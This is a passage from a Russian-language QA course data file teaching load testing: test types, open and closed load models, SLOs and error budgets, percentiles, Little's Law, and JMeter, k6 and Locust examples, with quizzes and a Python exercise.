                  text: 'Load — основной тест: проверяет, что система справляется с ожидаемой нагрузкой. Stress — находит точку, где всё ломается, и смотрит, восстанавливается ли система. Spike — имитация «Чёрной пятницы»: что будет, если за 10 секунд придёт в 10 раз больше пользователей. Soak — ловит утечки памяти, накопление соединений, деградацию за часы.',
                },
                {
                  type: 'note',
                  text: 'На собеседовании спросят: «Чем stress отличается от spike?». Ответ: stress — постепенное увеличение до предела (плавно упираемся в стену). Spike — резкий скачок (проверяем автовосстановление). Оба важны, но по-разному.',
                },
                {
                  type: 'h3',
                  text: 'Модели нагрузки: открытая и закрытая',
                },
                {
                  type: 'p',
                  text: 'Вид теста отвечает на вопрос «что мы делаем», модель — «как именно подаём нагрузку». Это разные оси, и путаница между ними даёт неверные выводы: закрытая модель скрывает деградацию, открытая — обнажает. Комбинировать их можно: stress обычно гоняют в закрытой модели, spike — в открытой.',
                },
                {
                  type: 'code',
                  caption: 'Две модели подачи нагрузки',
                  lang: 'text',
                  code: 'Закрытая (closed):\n  N виртуальных пользователей → каждый ждёт ответа → следующий запрос\n  RPS = N / W по закону Литтла; при росте latency RPS падает сам\n  Так работают JMeter threads и Locust users\n\nОткрытая (open):\n  λ запросов в секунду приходят по расписанию, ответа не ждут\n  При деградации RPS держится, растут очередь и latency\n  Так работают k6 arrival-rate сценарии и реальный трафик',
                },
                {
                  type: 'note',
                  text: 'Практический вывод: closed-модель «сама себя тормозит» — чем хуже система, тем меньше запросов она получает. Для проверки «выдержит ли Чёрная пятница» нужна открытая модель, иначе тест занизит проблему. На собеседовании: closed = threads, open = RPS.',
                },
              ],
            },
            {
              id: 'qa-l36-s2',
              title: 'Что НЕ надо тестировать нагрузкой',
              type: 'theory',
              blocks: [
                {
                  type: 'p',
                  text: 'Нагрузочное тестирование — дорогое: требует стенда, сопоставимого с продом, времени на прогон и разбор. Поэтому его делают не «для всего подряд».',
                },
                {
                  type: 'list',
                  items: [
                    'НЕ нужно: проверять UI-анимации, вёрстку, цвета — нагрузка не про это',
                    'НЕ нужно: гонять нагрузку на dev-стенде с 1 vCPU — результаты бессмысленны',
                    'НЕ нужно: имитировать нагрузку с одной машины — упрётесь в лимиты клиента',
                    'НЕ нужно: делать нагрузочный тест на каждый PR — только перед релизом или после крупных изменений',
                    'НЕ нужно: гонять нагрузку без baseline — не с чем сравнивать',
                  ],
                },
                {
                  type: 'note',
                  text: 'Нагрузочный стенд должен быть похож на прод: те же ресурсы (CPU, RAM, диск), та же БД, тот же объём данных. Иначе цифры не имеют смысла. «У меня на ноутбуке 100 RPS» — не аргумент для прода.',
                },
                {
                  type: 'p',
                  text: 'Бессмысленный нагрузочный тест хуже отсутствующего: он создаёт ложную уверенность. Прежде чем запускать, проверьте пять условий сопоставимости стенда — если хотя бы одно не выполнено, результат нельзя переносить на прод.',
                },
                {
                  type: 'table',
                  caption: 'Что моделируем и чем рискуем',
                  head: ['Что моделируем', 'Чем рискуем, если не смоделировать'],
                  rows: [
                    ['Объём данных', 'Индексы «летают» на 10k строк и умирают на 10M'],
                    ['Ресурсы и сеть', 'Тест на ноутбуке без задержек даёт оптимистичные цифры'],
                    ['Внешние API', 'Реальный платёжный шлюз под нагрузкой отвечает 429'],
                    ['Прогрев кэша', 'Первый прогон медленнее последующих — сравнение врёт'],
                    ['Конфигурация', 'dev-режим с debug=true искажает latency в разы'],
                  ],
                },
                {
                  type: 'note',
                  text: 'Перед большим прогоном делайте smoke на 10–50 пользователях: он проверяет, что сценарий вообще работает и данные не кончились. Найти ошибку в сценарии на 5-й минуте прогона на 500 пользователей дороже, чем за 30 секунд на десяти. И фиксируйте версию приложения, конфиг и seed данных — иначе повторный прогон не с чем сравнить.',
                },
              ],
            },
            {
              id: 'qa-l36-s3',
              title: 'SLA, SLO и error budget',
              type: 'theory',
              blocks: [
                {
                  type: 'p',
                  text: 'Нагрузочный тест бессмысленен без целевых цифр. Эти цифры формализуются в SLA/SLO — и именно они становятся критерием «прошёл / не прошёл» тест.',
                },
                {
                  type: 'list',
                  items: [
                    'SLA (Service Level Agreement) — юридическое обещание клиенту: «99.9% доступности, иначе штраф».',
                    'SLO (Service Level Objective) — внутренняя цель: «p95 latency < 500 мс, error rate < 1%».',
                    'SLI (Service Level Indicator) — метрика, которой измеряем: latency, error rate, RPS.',
                    'Error budget — «сколько можно ломать»: 100% − SLO. При SLO 99.9% бюджет = 43 минуты недоступности в месяц.',
                  ],
                },
                {
                  type: 'note',
                  text: 'Правило: нагрузочный тест «проходит», если SLI укладываются в SLO. «Просто посмотреть, что получится» — не тест, а прогулка. Всегда задавайте целевые цифры до запуска.',
                },
                {
                  type: 'h3',
                  text: 'Как вывести пороги теста из SLO',
                },
                {
                  type: 'p',
                  text: 'SLO задаётся на длинном окне (недели), тест длится минуты. Поэтому порог теста — не копия SLO, а проверка запаса: если на 30-минутном плато p95 уже равен границе SLO, то за месяц обязательно будут нарушения. Обычно порог теста строже SLO на 10–20%.',
                },
                {
                  type: 'code',
                  caption: 'Бюджет ошибок на прогон',
                  lang: 'python',
                  code: '# SLO: 99% запросов быстрее 500 мс, ошибок < 1%\np95_budget_ms = 500\nerror_budget = 0.01\n\n# прогон: 30 минут плато, ~50 000 запросов\ntotal_requests = 50_000\nallowed_errors = int(total_requests * error_budget)   # 500\nprint(f"допустимо ошибок: {allowed_errors}")\n\n# error budget в минутах недоступности за 30 дней\nminutes_in_month = 30 * 24 * 60\nfor slo in (99.0, 99.9, 99.99):\n    downtime = minutes_in_month * (1 - slo / 100)\n    print(f"SLO {slo}% -> {downtime:.1f} мин/мес")',
                },
                {
                  type: 'note',
                  text: 'Не путайте SLA и SLO при постановке порогов: SLA — юридическое обещание с штрафами, SLO — внутренняя цель. Нагрузочный тест проверяет SLO, потому что SLA — итог месяца, а не тридцатиминутного прогона.',
                },
              ],
            },
            {
              id: 'qa-l36-s4',
              title: 'Проверь себя',
              type: 'quiz',
              quiz: {
                kind: 'multiple',
                question: 'Какие виды нагрузочных тестов проверяют восстановление системы после перегрузки?',
                options: [
                  { id: 'a', text: 'Stress — система должна вернуться в норму после спада' },
                  { id: 'b', text: 'Smoke — базовая проверка' },
                  { id: 'c', text: 'Spike — проверка автовосстановления после пика' },
                  { id: 'd', text: 'Soak — проверка утечек за часы' },
                ],
                correct: ['a', 'c'],
                explanation:
                  'Stress и spike важны не только «выдержит ли», но и «как падает и восстанавливается». Хорошая система после перегрузки возвращается в норму за секунды, плохая — остаётся в деградации. Smoke и soak проверяют другое.',
              },
            },
            {
              id: 'qa-l36-s5',
              title: 'Проверь себя: SLA и SLO',
              type: 'quiz',
              quiz: {
                kind: 'matching',
                question: 'Сопоставьте термин и его назначение',
                pairs: [
                  { left: 'SLA', right: 'Юридическое обещание клиенту (штраф за нарушение)' },
                  { left: 'SLO', right: 'Внутренняя цель: p95 latency < 500 мс, error < 1%' },
                  { left: 'SLI', right: 'Метрика: latency, error rate, RPS' },
                  { left: 'Error budget', right: '100% − SLO: сколько можно ломать' },
                ],
                explanation:
                  'SLA — обещание клиенту (с деньгами). SLO — цель внутри (к чему стремимся). SLI — метрика, которой измеряем. Error budget — сколько «можно потратить» на инциденты. Нагрузочный тест проверяет SLO, а не SLA (SLA — итог месяца).',
              },
            },
          ],
        },
        {
          id: 'qa-l37',
          title: 'Метрики: RPS, latency, p95/p99, Little’s Law',
          minutes: 35,
          steps: [
            {
              id: 'qa-l37-s1',
              title: 'RPS и latency',
              type: 'theory',
              blocks: [
                {
                  type: 'p',
                  text: 'Две главные метрики нагрузки: сколько запросов в секунду система обрабатывает (RPS / throughput) и сколько времени уходит на один запрос (latency / response time). На собеседовании это спросят первым делом.',
                },
                {
                  type: 'code',
                  lang: 'text',
                  caption: 'Основные метрики',
                  code: 'RPS (Requests Per Second)   — сколько запросов в секунду обрабатывается\nTPS (Transactions Per Second) — то же для бизнес-транзакций (один «заказ» = 5 HTTP-запросов)\nLatency (Response Time)     — время ответа на ОДИН запрос, в мс\nThroughput                  — сколько данных/операций в единицу времени\nError Rate                  — доля неуспешных ответов, в % (5xx, таймауты)',
                },
                {
                  type: 'note',
                  text: 'RPS и latency — связаны: при постоянном числе одновременных пользователей рост latency ведёт к падению RPS. Нельзя «просто добавить пользователей» — упираешься в обработку. Об этом — Little\'s Law ниже.',
                },
                {
                  type: 'h3',
                  text: 'Кривая насыщения и точка колена',
                },
                {
                  type: 'mermaid',
                  caption: 'Как меняются RPS и latency с ростом нагрузки',
                  code: 'graph LR\n  A["Низкая нагрузка<br/>latency ~ const<br/>RPS растёт"] --> B["Колено<br/>latency растёт быстрее"]\n  B --> C["Насыщение<br/>RPS плато<br/>latency растёт"]\n  C --> D["Деградация<br/>RPS падает<br/>очередь, 5xx"]',
                },
                {
                  type: 'p',
                  text: 'Рабочая точка системы — до колена. После него добавление пользователей не увеличивает RPS: ресурс исчерпан, и всё лишнее превращается в очередь и latency. Это и есть ответ на классический вопрос «почему RPS не растёт, хотя пользователей добавили». Колено ищут серией ступенчатых прогонов по 5 минут: 50, 100, 200, 400 пользователей, затем строят график RPS и p95 и берут нагрузку, при которой p95 ещё в SLO.',
                },
                {
                  type: 'note',
                  text: 'В closed-модели после насыщения RPS падает сам — не путайте это с деградацией кода. Различайте по error rate и очереди: если ошибок нет, а RPS упал при тех же пользователях, вы просто перешли в открытую часть кривой. В открытой модели насыщение выглядит иначе: RPS держится, а latency растёт — это и есть накопление очереди.',
                },
              ],
            },
            {
              id: 'qa-l37-s2',
              title: 'Почему среднее врёт: p95 и p99',
              type: 'theory',
              blocks: [
                {
                  type: 'p',
                  text: 'Средняя latency — самая обманчивая метрика. Пример: 100 запросов, 99 по 100 мс, 1 запрос по 10 000 мс. Среднее = 199 мс. «Всё отлично!» — но 1% пользователей ждут 10 секунд и уходят.',
                },
                {
                  type: 'code',
                  lang: 'text',
                  caption: 'Перцентили на том же примере',
                  code: 'p50 (медиана)   = 100 мс   — половина пользователей быстрее\np90             = 100 мс   — 90% быстрее\np95             = 100 мс   — 95% быстрее\np99             = 10 000 мс — 1% ждут 10 секунд\nСреднее         = 199 мс   — «обманчивая» цифра',
                },
                {
                  type: 'list',
                  items: [
                    'p50 — типичный пользователь: если он медленный, всё плохо',
                    'p95 — «медленный хвост»: сюда попадают почти все реальные проблемы',
                    'p99 — экстремалы: чаще всего это тяжёлые запросы, долгие операции',
                    'p99.9 — уже редко используется вне высоконагруженных систем (Google, Netflix)',
                    'Среднее НЕ ИСПОЛЬЗУЙТЕ: оно прячет проблемы в хвосте',
                  ],
                },
                {
                  type: 'note',
                  text: 'На собеседовании спросят: «Что важнее — p50 или p99?». Правильный ответ: зависит от контекста. Для обычного сайта — p95 (5% пользователей уже значимо). Для платёжной системы — p99 (1% = миллионы). Никогда — среднее.',
                },
                {
                  type: 'h3',
                  text: 'Как считать перцентиль и почему нельзя усреднять',
                },
                {
                  type: 'code',
                  caption: 'Перцентиль на тех же 100 запросах',
                  lang: 'python',
                  code: 'import statistics\n\nlatencies = sorted([100] * 980 + [10_000] * 20)   # 2% медленных\n\ndef percentile(values, p):\n    k = (len(values) - 1) * p / 100\n    f, c = int(k), min(int(k) + 1, len(values) - 1)\n    return values[f] + (values[c] - values[f]) * (k - f)\n\nprint(percentile(latencies, 50))    # 100\nprint(percentile(latencies, 95))    # 100\nprint(percentile(latencies, 99))    # 10000\nprint(statistics.mean(latencies))   # 298.0 — «всё хорошо»',
                },
                {
                  type: 'p',
                  text: 'Перцентили нельзя усреднять между узлами: p95 двух серверов — не среднее их p95, а перцентиль объединённой выборки. Правильно агрегировать гистограммы (HdrHistogram, t-digest) или считать перцентиль по всем запросам сразу. Среднее по latency можно считать только как вспомогательную цифру: при 2% медленных запросов p99 уже показывает 10 секунд, а среднее — лишь 298 мс.',
                },
                {
                  type: 'note',
                  text: 'Что можно усреднять: error rate (взвешенно по числу запросов) и RPS (суммировать по узлам). Что нельзя: p95, p99 и максимум. В отчёте Grafana это частая ошибка — панель «average p95 across instances» врёт систематически.',
                },
              ],
            },
            {
              id: 'qa-l37-s3',
              title: 'Little\u2019s Law: связь пользователей, RPS и latency',
              type: 'theory',
              blocks: [
                {
                  type: 'p',
                  text: 'Закон Литтла — фундаментальная формула теории массового обслуживания. На собеседовании её любят. Без неё нельзя понять, почему «добавили пользователей, а RPS не вырос».',
                },
                {
                  type: 'code',
                  lang: 'text',
                  caption: 'Little\u2019s Law',
                  code: 'L = λ × W\n\nL — среднее число одновременных пользователей (concurrent users)\nλ — RPS (throughput, запросов в секунду)\nW — среднее время ответа (latency, в секундах)',
                },
                {
                  type: 'code',
                  lang: 'text',
                  caption: 'Примеры',
                  code: 'Система обрабатывает 100 RPS, latency = 200 мс (0.2 сек):\n  L = 100 × 0.2 = 20 одновременных пользователей\n\nМы хотим 1000 RPS при той же latency 200 мс:\n  L = 1000 × 0.2 = 200 одновременных пользователей\n  (нужны ресурсы на 200, а не на 20)\n\nЕсли RPS = 50, а latency выросла до 1 сек:\n  L = 50 × 1 = 50 пользователей одновременно\n  (latency выросла — значит, стало больше «в полёте»)',
                },
                {
                  type: 'note',
                  text: 'Формула Литтла работает для стабильной системы. Если система в деградации — очередь растёт нелинейно, и формула перестаёт предсказывать. Именно поэтому стресс-тест «ломает» систему резко, а не плавно.',
                },
                {
                  type: 'p',
                  text: 'В ёмкостном планировании закон Литтла отвечает на вопрос «сколько обработчиков нужно». Если W включает время в очереди, то при перегрузке W растёт, и L растёт при той же λ. Поэтому «добавить воркеров» помогает, только пока очередь не стала основным временем ответа. Проверка: если счётчик активных запросов на сервере стабильно упирается в размер пула, узкое место — пул, а не CPU.',
                },
                {
                  type: 'code',
                  caption: 'Сколько нужно одновременных обработчиков',
                  lang: 'python',
                  code: 'def required_workers(rps, latency_sec, headroom=1.3):\n    """Little\'s Law + запас на пики и GC-паузы."""\n    concurrency = rps * latency_sec\n    return round(concurrency * headroom, 1)\n\nprint(required_workers(200, 0.15))   # 39.0\nprint(required_workers(1000, 0.5))   # 650.0\nprint(required_workers(100, 2.0))    # 260.0 — latency выросла, нужно больше',
                },
                {
                  type: 'note',
                  text: 'Та же формула — для пула соединений к БД: pool_size ≥ RPS × среднее время запроса. Если пул меньше, запросы ждут соединения, W растёт, и throughput падает даже при свободном CPU. Это одна из самых частых причин «система не держит нагрузку».',
                },
              ],
            },
            {
              id: 'qa-l37-s4',
              title: 'Проверь себя',
              type: 'quiz',
              quiz: {
                kind: 'fill',
                question: 'Система обрабатывает 200 RPS, средняя latency 0.5 сек. Сколько одновременных пользователей по Little\u2019s Law? (только число)',
                accepted: ['100', '100 пользователей'],
                placeholder: 'число',
                hint: 'L = λ × W',
                explanation:
                  'L = 200 × 0.5 = 100. То есть при 200 запросах в секунду и полусекундном ответе «в полёте» одновременно находится 100 запросов. Это и есть concurrent users.',
              },
            },
            {
              id: 'qa-l37-s5',
              title: 'Практика: Little\u2019s Law в коде',
              type: 'theory',
              blocks: [
                {
                  type: 'p',
                  text: 'Формула Литтла позволяет быстро посчитать ресурсы для целевого RPS. Практическая задача из жизни: «сколько одновременных пользователей выдержит система, если мы хотим 500 RPS при latency 100 мс».',
                },
                {
                  type: 'python',
                  python: {
                    starterCode: 'rps = 500           # целевой RPS\nlatency_sec = 0.1   # средняя latency, секунды\n\n# Задача: посчитать concurrent users по Little\u2019s Law.\n# Формула: L = rps * latency_sec\n\nconcurrent = None  # TODO\nprint(concurrent)\n',
                    task: 'Посчитайте `concurrent = rps * latency_sec` и выведите. Для 500 RPS и 0.1 сек — ожидается 50.',
                    solution: 'rps = 500\nlatency_sec = 0.1\n\nconcurrent = rps * latency_sec\nprint(concurrent)',
                    expected: { type: 'stdout', value: '50.0' },
                    hint: 'concurrent = rps * latency_sec; print(concurrent)',
                  },
                },
                {
                  type: 'note',
                  text: 'По этой цифре (50 concurrent) считают пул потоков, размер connection pool к БД, число воркеров приложения. Если добавить пользователей сверх этого — не вырастет RPS, вырастет latency (Little\'s Law: λ фиксирован, W растёт → L растёт).',
                },
                {
                  type: 'p',
                  text: 'Обратная задача встречается чаще прямой: известен пул (например, 20 воркеров) и latency, нужно понять потолок RPS. Из L = λW следует λ = L / W. Если latency выросла с 0.2 до 1 секунды, потолок падает с 100 до 20 RPS при том же пуле. Формула линейна по latency: вдвое медленнее ответ — вдвое ниже потолок.',
                },
                {
                  type: 'code',
                  caption: 'Потолок RPS по пулу и latency',
                  lang: 'python',
                  code: 'def max_rps(concurrency, latency_sec):\n    """Little\'s Law: lambda = L / W."""\n    return concurrency / latency_sec\n\npool = 20\nfor latency in (0.1, 0.2, 0.5, 1.0):\n    print(f"W={latency}s -> {max_rps(pool, latency):.0f} RPS")\n# W=0.1s -> 200 RPS\n# W=0.2s -> 100 RPS\n# W=0.5s -> 40 RPS\n# W=1.0s -> 20 RPS',
                },
                {
                  type: 'note',
                  text: 'Цифра — теоретический потолок при идеальном распределении, а не гарантия: запас 20–30% на пики всё равно нужен. И помните, что формула описывает стабильную систему; в деградации очередь растёт нелинейно. Обратный расчёт тоже полезен: если SLO требует 500 RPS при W = 0.2 с, нужно 100 одновременных обработчиков — это число идёт в заявку на ресурсы.',
                },
              ],
            },
          ],
        },
        {
          id: 'qa-l38',
          title: 'Инструменты: JMeter, k6, Locust',
          minutes: 25,
          steps: [
            {
              id: 'qa-l38-s1',
              title: 'Четыре инструмента и когда что',
              type: 'theory',
              blocks: [
                {
                  type: 'table',
                  caption: 'Сравнение',
                  head: ['Инструмент', 'Язык', 'Плюсы', 'Минусы'],
                  rows: [
                    ['JMeter', 'Java (GUI)', 'Стандарт индустрии, GUI, плагины, отчёты', 'Тяжёлый, GUI тормозит, «клик-клик» вместо кода'],
                    ['k6', 'JavaScript', 'Современный, CLI-first, отличные отчёты, friendly к разработчикам', 'Только JS, экосистема меньше'],
                    ['Locust', 'Python', 'Код вместо GUI, легко расширить, распределённый из коробки', 'Меньше готовых отчётов, нужен Python'],
                    ['Gatling', 'Scala', 'Очень быстрый, красивый отчёт HTML', 'Только Scala (высокий порог для тестировщика)'],
                  ],
                },
                {
                  type: 'p',
                  text: 'Для тестировщика с Python — Locust оптимален: пишете сценарий как обычный Python-код, легко параметризовать, встроенный веб-интерфейс с графиками. k6 — если команда JS. JMeter — если в компании он уже стандарт, или нужен GUI для нетехнических коллег.',
                },
                {
                  type: 'note',
                  text: 'На собеседовании часто спрашивают: «Каким инструментом вы работали?». Правильный ответ — назвать 1–2 и объяснить, чем они отличаются. «Работал с JMeter и k6, выбирал k6 за code-first подход» звучит лучше, чем «только слышал про JMeter».',
                },
                {
                  type: 'h3',
                  text: 'k6: нагрузка как код',
                },
                {
                  type: 'code',
                  caption: 'k6: профиль и пороги в одном файле',
                  lang: 'javascript',
                  code: 'import http from \'k6/http\';\nimport { check, sleep } from \'k6\';\n\nexport const options = {\n  stages: [\n    { duration: \'1m\', target: 50 },   // ramp-up\n    { duration: \'5m\', target: 50 },   // плато\n    { duration: \'30s\', target: 0 },   // ramp-down\n  ],\n  thresholds: {\n    http_req_failed: [\'rate<0.01\'],\n    http_req_duration: [\'p(95)<500\'],\n  },\n};\n\nexport default function () {\n  const res = http.get(\'https://staging.example.com/api/products\');\n  check(res, { \'status 200\': (r) => r.status === 200 });\n  sleep(1);                            // think time\n}',
                },
                {
                  type: 'p',
                  text: 'k6 ценят за декларативность: профиль нагрузки и пороги живут в одном файле рядом с кодом, thresholds валят прогон с ненулевым exit code, а отчёты выгружаются в JSON/CSV. Это делает нагрузочный тест обычным шагом CI, а не отдельным ритуалом.',
                },
                {
                  type: 'note',
                  text: 'Ограничения тоже есть: GUI нет, сложные протоколы требуют расширений, а порог p95 считается по всему прогону — включая ramp-up. Для точного замера отделяйте плато тегами или отдельным прогоном.',
                },
              ],
            },
            {
              id: 'qa-l38-s2',
              title: 'Архитектура нагрузочного теста',
              type: 'theory',
              blocks: [
                {
                  type: 'p',
                  text: 'Любой нагрузочный тест — это три компонента, которые надо продумать ДО запуска. Без этого получите цифры, которым нельзя верить.',
                },
                {
                  type: 'list',
                  items: [
                    'Профиль нагрузки (load profile): сколько пользователей, за сколько секунд ramp-up, сколько держим плато, за сколько гасим',
                    'Сценарий (user scenario): что делает виртуальный пользователь — логин, поиск, оформление заказа',
                    'Данные (test data): уникальные пользователи, товары, промокоды — чтобы не упереться в БД на одинаковых данных',
                  ],
                },
                {
                  type: 'code',
                  lang: 'text',
                  caption: 'Типичный профиль нагрузки',
                  code: 'Ramp-up:  0 → 500 пользователей за 60 секунд   (плавно)\nPlateau:  500 пользователей 30 минут             (основной замер)\nRamp-down: 500 → 0 за 30 секунд                   (плавно)\n\nЗамер метрик: только на плато (ramp-up и down искажают)\nОшибки:      5xx считаем, 4xx (валидация) — по сценарию',
                },
                {
                  type: 'note',
                  text: 'Ramp-up — критичен. Если «вбросить» 500 пользователей за секунду — получите spike, а не load-тест. Плавный ramp-up даёт системе прогреться (JIT, кэши, connection pool). На собеседовании это любят спрашивать.',
                },
                {
                  type: 'h3',
                  text: 'Think time: пауза делает нагрузку реалистичной',
                },
                {
                  type: 'p',
                  text: 'Без паузы виртуальный пользователь ведёт себя как бот: отправил запрос, дождался ответа, тут же отправил следующий. Реальный человек думает 2–10 секунд. Think time напрямую влияет на результат: 500 пользователей с паузой 3 секунды дают совсем другой RPS, чем 500 без паузы.',
                },
                {
                  type: 'code',
                  caption: 'Два способа задать паузу в Locust',
                  lang: 'python',
                  code: 'from locust import HttpUser, task, between, constant_throughput\n\nclass Reader(HttpUser):\n    # closed-модель: пауза между запросами 2–5 секунд\n    wait_time = between(2, 5)\n\n    @task\n    def view(self):\n        self.client.get("/api/products")\n\nclass Payer(HttpUser):\n    # ограничение темпа: не чаще 1 запроса в 2 секунды на пользователя\n    wait_time = constant_throughput(0.5)\n\n    @task\n    def pay(self):\n        self.client.post("/api/pay", json={"order_id": 1})',
                },
                {
                  type: 'note',
                  text: 'Не ставьте think time 0 «чтобы быстрее прогнать»: это уже stress, а не load, и цифры нельзя сравнивать с продом. И наоборот: слишком большая пауза маскирует узкие места — система успевает «отдышаться» между запросами.',
                },
              ],
            },
            {
              id: 'qa-l38-s3',
              title: 'Проверь себя',
              type: 'quiz',
              quiz: {
                kind: 'single',
                question: 'Какая метрика надёжнее всего покажет, что «медленные пользователи страдают»?',
                options: [
                  { id: 'a', text: 'Средняя latency' },
                  { id: 'b', text: 'p95 или p99 latency' },
                  { id: 'c', text: 'RPS' },
                  { id: 'd', text: 'Error rate' },
                ],
                correct: ['b'],
                explanation:
                  'p95 показывает, что 5% пользователей медленнее указанного значения. Среднее прячет хвост: 100 мс среднее при 1% запросов по 10 сек — это «всё хорошо» по среднему и «катастрофа» для тех 1%.',
              },
            },
            {
              id: 'qa-l38-s4',
              title: 'Error rate: когда 5xx — это провал',
              type: 'theory',
              blocks: [
                {
                  type: 'p',
                  text: 'RPS и latency — половина картины. Вторая — error rate. Нагрузочный тест, где 100% запросов успешны, но RPS в 10 раз ниже цели — провал. И наоборот: RPS высокий, но 30% запросов отдают 500 — тоже провал, только другой.',
                },
                {
                  type: 'table',
                  caption: 'Что считать ошибкой в нагрузочном тесте',
                  head: ['Код', 'Ошибка?', 'Почему'],
                  rows: [
                    ['200, 201, 204', 'Нет', 'Успех'],
                    ['400, 422 (валидация)', 'По сценарию', 'Если нагрузка шлёт невалидные данные — это норма; если валидные — баг'],
                    ['401, 403', 'Да', 'Проблема с авторизацией — либо токен, либо права'],
                    ['404', 'Зависит', 'Если ресурс должен быть — баг; если проверяем «нет такого» — норма'],
                    ['429 (rate limit)', 'Да', 'Сервер не справляется с потоком — реальная деградация'],
                    ['500, 502, 503, 504', 'Да', 'Сервер упал или не успел — критично'],
                    ['timeout', 'Да', 'Запрос дольше таймаута — деградация'],
                  ],
                },
                {
                  type: 'note',
                  text: 'Правило: error rate > 1% — уже проблема. В SLO обычно закладывают 0.1–1%. Если 5xx больше — нагрузочный тест провален, даже если RPS «красивый». На собеседовании: «какой error rate нормален?» — «зависит от SLO, обычно < 1%».',
                },
                {
                  type: 'p',
                  text: 'Ошибка ошибке рознь: 401 из-за истёкшего токена теста — это баг теста, а не сервера; 400 при негативном кейсе — ожидаемый результат; 5xx и таймауты — всегда деградация. Поэтому error rate смотрят по эндпоинтам и типам, а не одним общим процентом. Таймауты и connection errors считайте отдельно: в отчёте они могут не попасть в коды ответов, но означают деградацию.',
                },
                {
                  type: 'code',
                  caption: 'Проверка SLO по сводке k6',
                  lang: 'python',
                  code: 'import json\n\nwith open("summary.json") as f:\n    data = json.load(f)\n\nmetrics = data["metrics"]\nfailed = metrics["http_req_failed"]["values"]["rate"]\np95 = metrics["http_req_duration"]["values"]["p(95)"]\n\nprint(f"error rate: {failed:.2%}")\nprint(f"p95: {p95:.0f} ms")\nassert failed < 0.01, "SLO по ошибкам нарушен"\nassert p95 < 500, "SLO по latency нарушен"',
                },
                {
                  type: 'note',
                  text: 'Считайте 429 отдельно от 500: rate limit — это корректная защита сервера, но для нагрузочного теста она означает, что реальные пользователи упрутся в тот же лимит. Если 429 появляется на нагрузке ниже ожидаемой — лимит настроен слишком жёстко.',
                },
              ],
            },
            {
              id: 'qa-l38-s5',
              title: 'Проверь себя: инструменты',
              type: 'quiz',
              quiz: {
                kind: 'matching',
                question: 'Сопоставьте инструмент и его ключевую особенность',
                pairs: [
                  { left: 'JMeter', right: 'GUI, плагины, стандарт индустрии' },
                  { left: 'k6', right: 'JS, CLI-first, отличные отчёты' },
                  { left: 'Locust', right: 'Python-код, распределённый из коробки' },
                  { left: 'Gatling', right: 'Scala, красивый HTML-отчёт' },
                ],
                explanation:
                  'JMeter — старый стандарт с GUI. k6 — современный CLI-first на JS. Locust — Python-код. Gatling — Scala, самый быстрый. Для Python-команды в 2025 — Locust или k6. На собеседовании называйте 1–2 и объясняйте выбор.',
              },
            },
          ],
        },
        {
          id: 'qa-l39',
          title: 'Locust на практике',
          minutes: 30,
          steps: [
            {
              id: 'qa-l39-s1',
              title: 'Первый нагрузочный тест',
              type: 'theory',
              blocks: [
                {
                  type: 'code',
                  lang: 'bash',
                  caption: 'Установка',
                  code: 'pip install locust',
                },
                {
                  type: 'code',
                  lang: 'python',
                  caption: 'locustfile.py — простейший сценарий',
                  code: 'from locust import HttpUser, task, between\n\nclass WebsiteUser(HttpUser):\n    wait_time = between(1, 3)   # пауза между задачами 1–3 сек\n\n    @task(3)                    # вес 3 — выполняется в 3 раза чаще\n    def view_homepage(self):\n        self.client.get("/")\n\n    @task(1)\n    def view_product(self):\n        self.client.get("/products/1")\n\n    def on_start(self):\n        # выполняется один раз в начале для каждого пользователя\n        self.client.post("/login", json={"email": "test@example.com", "password": "secret"})',
                },
                {
                  type: 'code',
                  lang: 'bash',
                  caption: 'Запуск',
                  code: '# С веб-интерфейсом (http://localhost:8089)\nlocust -f locustfile.py --host=https://staging.example.com\n\n# Headless, для CI\nlocust -f locustfile.py \\\n  --host=https://staging.example.com \\\n  --users=500 --spawn-rate=10 --run-time=30m \\\n  --headless --csv=result',
                },
                {
                  type: 'list',
                  items: [
                    'HttpUser — виртуальный пользователь, у каждого свой session',
                    'wait_time = between(1, 3) — пауза между задачами (реалистичнее, чем «долбить нон-стоп»)',
                    '@task(weight) — вес: 3 значит в 3 раза чаще, чем вес 1',
                    'on_start — один раз при старте (логин, прогрев)',
                    '--users=500 --spawn-rate=10 — 500 пользователей, по 10 в секунду (ramp-up 50 сек)',
                  ],
                },
                {
                  type: 'h3',
                  text: 'Проверки внутри Locust',
                },
                {
                  type: 'code',
                  caption: 'catch_response: бизнес-ошибка вместо «200 — значит ок»',
                  lang: 'python',
                  code: 'from locust import HttpUser, task\n\nclass SiteUser(HttpUser):\n    @task\n    def product(self):\n        with self.client.get("/api/products/7", catch_response=True) as resp:\n            if resp.status_code != 200:\n                resp.failure(f"HTTP {resp.status_code}")\n            elif "price" not in resp.json():\n                resp.failure("в ответе нет поля price")',
                },
                {
                  type: 'p',
                  text: 'Без catch_response Locust считает ошибкой только сетевые сбои и 5xx. Ответ 200 с пустым телом, неверной схемой или «извините, попробуйте позже» пройдёт как успех и занизит error rate. Явные проверки превращают нагрузочный тест в тест, а не в генератор трафика. Держите проверки дешёвыми: разбор JSON и вычисления съедают CPU генератора, и на высоких RPS тест начинает мерить сам себя.',
                },
                {
                  type: 'note',
                  text: 'Используйте name= для динамических URL: self.client.get(f"/api/orders/{oid}", name="/api/orders/:id"). Иначе отчёт распухнет до тысяч строк и по нему нельзя будет посчитать p95 по эндпоинту.',
                },
              ],
            },
            {
              id: 'qa-l39-s2',
              title: 'Параметризация и реалистичные сценарии',
              type: 'theory',
              blocks: [
                {
                  type: 'code',
                  lang: 'python',
                  caption: 'Разные пользователи, разные данные',
                  code: 'import random\nfrom locust import HttpUser, task, between, SequentialTaskSet\n\nclass UserFlow(SequentialTaskSet):\n    """Последовательный сценарий: логин → поиск → заказ"""\n\n    def on_start(self):\n        self.email = f"user{random.randint(1, 100000)}@test.com"\n        self.client.post("/api/auth/register", json={\n            "email": self.email,\n            "password": "secret123",\n        })\n        resp = self.client.post("/api/auth/login", json={\n            "email": self.email, "password": "secret123",\n        })\n        self.token = resp.json()["token"]\n\n    @task\n    def search_products(self):\n        self.client.get(\n            "/api/products/search",\n            params={"q": random.choice(["iphone", "laptop", "book"])},\n            headers={"Authorization": f"Bearer {self.token}"},\n        )\n\n    @task\n    def create_order(self):\n        self.client.post(\n            "/api/orders",\n            json={\n                "items": [{"product_id": random.randint(1, 100), "qty": 1}],\n                "promo": random.choice([None, "SAVE10", "WELCOME"]),\n            },\n            headers={"Authorization": f"Bearer {self.token}"},\n        )\n\nclass WebsiteUser(HttpUser):\n    wait_time = between(1, 5)\n    tasks = [UserFlow]',
                },
                {
                  type: 'list',
